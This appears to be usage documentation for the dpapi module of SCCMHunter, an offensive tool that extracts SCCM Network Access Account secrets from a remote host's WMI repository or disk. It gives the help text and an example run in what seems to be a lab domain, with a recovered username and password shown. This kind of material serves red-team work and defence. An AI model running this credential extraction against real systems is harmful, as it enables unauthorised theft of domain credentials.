## Using the dpapi module

### Description

Recover SCCM Network Access Account credentials from a remote target system. 

### Requirements

Valid credentials for a local administrator on the target system
### Usage
```
└─# python3 sccmhunter.py dpapi -h                                                                                   
SCCMHunter v1.0.8 by @unsigned_sh0rt

 Usage: sccmhunter dpapi [OPTIONS] COMMAND [ARGS]...

 Extract SCCM secrets from DPAPI encrypted blobs, requires Local Administrator privileges.

╭─ Options ────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╮
│ *          -u                   TEXT           Username [default: None] [required]                                               │
│            -p                   TEXT           Password                                                                          │
│            -d                   TEXT           Target domain                                                                     │
│            -dc-ip               TEXT           IP address or FQDN of domain controller (Use FQDN if Kerberos is used)            │
│                                                [default: None]                                                                   │
│ *          -target              TEXT           Target hostname [default: None] [required]                                        │
│            -k                                  Use Kerberos authentication                                                       │
│            -no-pass                            don't ask for password (useful for -k)                                            │
│            -hashes              LMHASH:NTHASH  LM and NT hashes, format is LMHASH:NTHASH [default: None]                         │
│            -aesKey              HEX KEY        AES key to use for Kerberos Authentication (128 or 256 bits) [default: None]      │
│            -wmi                                Extract SCCM secrets stored in the WMI repository.                                │
│            -disk                               Extract SCCM secrets from disk (OBJECTS.DATA), useful for accessing potentially   │
│                                                changed or deleted secrets.                                                       │
│            -both                               Combines both WMI and disk methods to retrieve SCCM secrets.                      │
│            -debug                              Enable Verbose Logging                                                            │
│            -impacket-debug                     Enable Impacket Logging                                                           │
│    --help  -h                                  Show this message and exit.                                                       │
╰──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
                                                      
```


### Examples
```
└─$ python3 sccmhunter.py dpapi -u domainadmin -p password -d ludus.domain -target workstation.ludus.domain -wmi
SCCMHunter v1.0.8 by @unsigned_sh0rt

[13:09:04] INFO     [*] Starting SCCM secrets extraction via WMI

[13:09:04] INFO     [+] Found NAA credentials
[13:09:05] INFO     [!] LSA hashes extraction failed: 'HashRecords'
[13:09:05] INFO             - NetworkAccessUsername: ludus\sccm_naa
[13:09:05] INFO             - NetworkAccessPassword: Password123
[13:09:06] INFO     [+] Found Task Sequence
[13:09:06] INFO             - Task Sequence: <sequence version="3.10"/>

[13:09:06] INFO             - Task Sequence: <sequence version="3.10"/>

[13:09:06] INFO             - Task Sequence: <sequence version="3.10"/>

[13:09:06] INFO             - Task Sequence: <sequence version="3.10"/>


[13:09:06] INFO     [*] WMI SCCM secrets dump complete  
```